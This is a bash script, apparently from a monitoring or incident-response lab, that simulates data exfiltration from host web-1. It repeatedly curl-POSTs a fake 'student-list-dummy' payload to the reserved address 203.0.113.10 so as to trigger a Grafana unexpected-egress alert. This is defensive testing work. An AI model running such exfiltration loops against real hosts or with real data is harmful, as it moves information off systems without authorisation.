#!/usr/bin/env bash
# S4 2부: web-1 에서 외부 예약 주소(203.0.113.10:443)로 반복 연결을 시도한다.
# 203.0.113.0/24 는 문서용 예약 대역(RFC 5737)이라 실제 수신자가 없다. 보내는 데이터도 가짜다.
#   ./scenarios/s4-security/simulate-exfil.sh [초]   (기본 120)
set -euo pipefail
# shellcheck source=scripts/lib.sh
. "$(dirname "$0")/../../scripts/lib.sh"
require_ssh_conf

DUR=${1:-120}
HOST=${EXFIL_HOST:-web-1}
DEST=203.0.113.10
echo "$HOST → $DEST:443 연결 시도 ${DUR}초 ($(utc_now))"
rssh "$HOST" "end=\$((\$(date +%s) + $DUR)); n=0; ok=0
while [ \$(date +%s) -lt \$end ]; do
  n=\$((n + 1))
  if curl -s -o /dev/null -m 3 --connect-timeout 3 -X POST --data 'fake=student-list-dummy' https://$DEST/upload; then ok=\$((ok + 1)); fi
  sleep 1
done
echo \"시도 \$n 회, 성공 \$ok 회\""
echo "끝 ($(utc_now)). Grafana 의 UnexpectedEgress 알림과 seatrush_egress_unexpected_connections 를 확인한다."
